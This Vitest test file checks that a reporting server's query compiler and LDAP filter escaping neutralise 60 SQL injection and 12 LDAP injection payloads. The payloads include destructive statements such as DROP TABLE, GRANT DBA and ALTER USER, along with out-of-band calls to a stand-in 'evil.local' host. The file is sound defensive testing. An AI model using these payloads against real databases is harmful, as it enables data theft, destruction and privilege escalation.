import { describe, expect, it, vi } from "vitest";
import { compileQuery, type AuthorizationContext } from "../../src/server/domain/compiler/compiler.js";
import { buildVisualQuery } from "../../src/server/domain/visual/queryBuilder.js";
import { escapeFilter } from "../../src/server/auth/ad/filter.js";
import { mapOracleError } from "../../src/server/db/errorMapper.js";
import { signAccessToken, verifyAccessToken } from "../../src/server/auth/jwt.js";
import {
  assertSessionAlive,
  runWithExecutionSession,
  type ExecutionSession,
} from "../../src/server/db/executionSession.js";
import {
  cancelInFlightExecution,
  registerInFlight,
  unregisterInFlight,
} from "../../src/server/services/executionTracker.js";

const SQLI_PAYLOADS_60: string[] = [
  "' OR '1'='1",
  "' OR 1=1 --",
  "'; DROP TABLE DZ_USERS; --",
  "' UNION SELECT NULL, username, password FROM users --",
  "1; EXEC xp_cmdshell('dir')",
  "admin'--",
  "' OR 'x'='x",
  "') OR ('1'='1",
  "1' AND (SELECT COUNT(*) FROM ALL_TABLES) > 0 --",
  "' || UTL_HTTP.REQUEST('http://evil.local') || '",
  "1' WAITFOR DELAY '0:0:5'--",
  "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
  "\" OR \"\"=\"",
  "'; INSERT INTO DZ_USERS VALUES ('x');--",
  "1 OR 1=1",
  "1' ORDER BY 100--",
  "1' GROUP BY 1,2,3--",
  "' HAVING 1=1--",
  "' AND ASCII(SUBSTR((SELECT USER FROM DUAL),1,1))>64--",
  "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT USER FROM DUAL)))--",
  "'; TRUNCATE TABLE DZ_AUDIT_EVENTS;--",
  "1' UNION ALL SELECT 1,2,3 FROM DUAL--",
  "' OR EXISTS(SELECT * FROM DZ_ROLES)--",
  "1'; SHUTDOWN;--",
  "'; GRANT DBA TO PUBLIC;--",
  "1'/*comment*/OR/*comment*/1=1--",
  "' OR '1'='1' /*",
  "1' AND 1=CAST((SELECT BANNER FROM V$VERSION) AS INT)--",
  "' OR 1=1#",
  "1' AND SLEEP(5)--",
  "%27%20OR%201%3D1--",
  "\\'; DROP TABLE USERS;--",
  "1' INTO OUTFILE '/tmp/x'--",
  "' UNION SELECT banner,null FROM v$version--",
  "1' AND (SELECT 1 FROM DUAL WHERE 1=1)=1--",
  "' OR 'a' LIKE 'a",
  "1' OR '1'='1' LIMIT 1--",
  "'; BEGIN EXECUTE IMMEDIATE 'DROP TABLE X'; END;--",
  "1' || (SELECT SYS_CONTEXT('USERENV','CURRENT_USER') FROM DUAL) || '",
  "' AND 1=UTL_INADDR.GET_HOST_ADDRESS('evil.local')--",
  "1' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT USER FROM DUAL))--",
  "' OR 1=1 OFFSET 0 ROWS FETCH NEXT 1 ROWS ONLY--",
  "1' FOR UPDATE--",
  "1' LOCK TABLE DZ_USERS IN EXCLUSIVE MODE--",
  "'; ALTER USER DZAPP IDENTIFIED BY hack;--",
  "1' AND REGEXP_LIKE(USER,'.*')--",
  "' OR CHR(65)=CHR(65)--",
  "1' AND TO_CHAR(1)=1--",
  "1' UNION SELECT table_name,null FROM user_tables--",
  "1' UNION SELECT column_name,null FROM user_tab_columns--",
  "' OR ROWID IS NOT NULL--",
  "1' AND ROWNUM=1--",
  "1' MINUS SELECT * FROM DUAL--",
  "1' INTERSECT SELECT * FROM DUAL--",
  "'; SAVEPOINT sp1;--",
  "'; ROLLBACK;--",
  "'; COMMIT;--",
  "1' AND 0=(SELECT COUNT(*) FROM DZ_USERS)--",
  "' OR 2>1--",
  "1'/**/;DROP TABLE T;--",
];

const LDAPI_PAYLOADS_12: string[] = [
  "*",
  "admin*",
  "*)(uid=*))(|(uid=*",
  "jdoe)(|(objectClass=*)",
  "\\2a",
  "user(cn=*)",
  "a\\b\\c",
  "admin\0ignored",
  "cn=admin/ou=users",
  "*))%00",
  "(|(mail=*)(sAMAccountName=*))",
  "\\)(objectClass=*",
];

const authz: AuthorizationContext = {
  permittedColumns: new Map([
    [
      "CUST_ID",
      {
        columnKey: "CUST_ID",
        resultAlias: "CUST_ID",
        isSelectable: true,
        isDefaultOutput: true,
        isSortable: true,
        dataxDataType: "NUMBER",
      },
    ],
    [
      "CUST_NAME",
      {
        columnKey: "CUST_NAME",
        resultAlias: "CUST_NAME",
        isSelectable: true,
        isDefaultOutput: true,
        isSortable: true,
        dataxDataType: "TEXT",
      },
    ],
  ]),
  permittedFilterFields: new Map([
    [
      "CUST_NAME",
      {
        fieldKey: "CUST_NAME",
        expression: '"CUST_NAME"',
        dataxDataType: "TEXT",
        isCaseInsensitive: true,
        isLargeInputEnabled: false,
        allowedOperators: ["EQ", "CONTAINS"],
      },
    ],
  ]),
};

describe("Phase 12: SQLi (60), LDAPi (12) & Chaos Verification", () => {
  it("neutralizes all 60 SQL injection payloads via bind parameters and identifier rejection", () => {
    expect(SQLI_PAYLOADS_60).toHaveLength(60);

    for (const payload of SQLI_PAYLOADS_60) {
      // 1. In filter values: always parameterized into bindParams, never concatenated into SQL
      const compiled = compileQuery({
        adminSql: "SELECT CUST_ID, CUST_NAME FROM SALES.V_CUSTOMERS",
        filterMode: "WRAP",
        authz,
        filterTree: {
          type: "group",
          logic: "AND",
          children: [{ type: "condition", fieldKey: "CUST_NAME", operator: "EQ", value: payload }],
        },
        page: 1,
        pageSize: 50,
      });
      expect(compiled.sql).not.toContain(payload);
      expect(Object.values(compiled.bindParams)).toContain(payload.toUpperCase());

      // 2. In column identifiers / visual identifiers: always rejected
      expect(() =>
        compileQuery({
          adminSql: "SELECT CUST_ID, CUST_NAME FROM SALES.V_CUSTOMERS",
          filterMode: "WRAP",
          authz,
          selectedColumns: [payload],
          page: 1,
          pageSize: 50,
        })
      ).toThrow();

      expect(() =>
        buildVisualQuery(
          {
            baseTable: { sourceId: "s1", oracleOwner: "SALES", oracleName: "V_CUSTOMERS", alias: "T0" },
            joins: [],
            columns: [
              {
                tableAlias: "T0",
                columnName: payload,
                columnKey: "COL1",
                displayLabel: "Col",
                dataxDataType: "TEXT",
              },
            ],
            filterFields: [],
            baseFilters: [],
            parameters: [],
            defaultSorts: [],
          },
          new Map([
            [
              "s1",
              {
                sourceId: "s1",
                oracleOwner: "SALES",
                oracleName: "V_CUSTOMERS",
                columns: new Map([["CUST_ID", "NUMBER"], ["CUST_NAME", "TEXT"]]),
              },
            ],
          ])
        )
      ).toThrow();
    }
  });

  it("neutralizes all 12 LDAP injection payloads via RFC 4515 escapeFilter", () => {
    expect(LDAPI_PAYLOADS_12).toHaveLength(12);

    for (const payload of LDAPI_PAYLOADS_12) {
      if (payload.includes("\0")) {
        expect(() => escapeFilter(payload)).toThrow(/Invalid LDAP filter input/);
      } else {
        const escaped = escapeFilter(payload);
        expect(escaped).not.toMatch(/(?<!\\)[*()/\0]/);
        expect(escaped).not.toContain("*");
        expect(escaped).not.toContain("(");
        expect(escaped).not.toContain(")");
      }
    }
  });

  it("handles chaos scenarios: Oracle down (503), AD down while sessions survive, timeout/cancel, and stream disconnect cleanup", async () => {
    // 1. Oracle down -> 503
    const oraDown = mapOracleError({ errorNum: 12541, message: "TNS:no listener" }, true);
    expect(oraDown.statusCode).toBe(503);
    expect(oraDown.code).toBe("ORACLE_UNAVAILABLE");

    // 2. AD down -> existing JWT sessions still verify locally without AD
    process.env.ORACLE_USER = process.env.ORACLE_USER ?? "DZAPP";
    process.env.ORACLE_PASSWORD = process.env.ORACLE_PASSWORD ?? "secret";
    process.env.SESSION_SECRET = "a".repeat(64);
    process.env.DOWNLOAD_TOKEN_SECRET = process.env.DOWNLOAD_TOKEN_SECRET ?? "b".repeat(64);
    const token = signAccessToken({
      sub: "user-1",
      sid: "sess-1",
      ep: 1,
      sam: "jdoe",
      name: "Jane Doe",
      perm: ["report.run"],
    });
    const verified = verifyAccessToken(token);
    expect(verified?.sam).toBe("jdoe");

    // 3. Query timeout -> 504 EXECUTION_TIMEOUT via assertSessionAlive & runWithExecutionSession
    const breakFn = vi.fn(async () => {});
    const expiredSession: ExecutionSession = {
      executionId: "exec-timeout-1",
      userId: "user-1",
      conn: { break: breakFn } as never,
      deadlineMs: Date.now() - 10,
      cancelled: false,
      timedOut: false,
      broken: false,
    };
    expect(() => assertSessionAlive(expiredSession)).toThrow(/timed out/i);
    try {
      assertSessionAlive(expiredSession);
    } catch (e) {
      expect((e as { statusCode: number }).statusCode).toBe(504);
    }

    // 4. Client disconnect / cancel mid-stream triggers conn.break()
    const streamSession: ExecutionSession = {
      executionId: "exec-chaos-1",
      userId: "user-1",
      conn: { break: breakFn } as never,
      deadlineMs: Date.now() + 60_000,
      cancelled: false,
      timedOut: false,
      broken: false,
    };
    await runWithExecutionSession(streamSession, async () => {
      registerInFlight(streamSession);
      const cancelledOk = cancelInFlightExecution("exec-chaos-1", "user-1");
      expect(cancelledOk).toBe(true);
      expect(breakFn).toHaveBeenCalledTimes(1);
      expect(streamSession.broken).toBe(true);
      unregisterInFlight("exec-chaos-1");
    });
  });
});
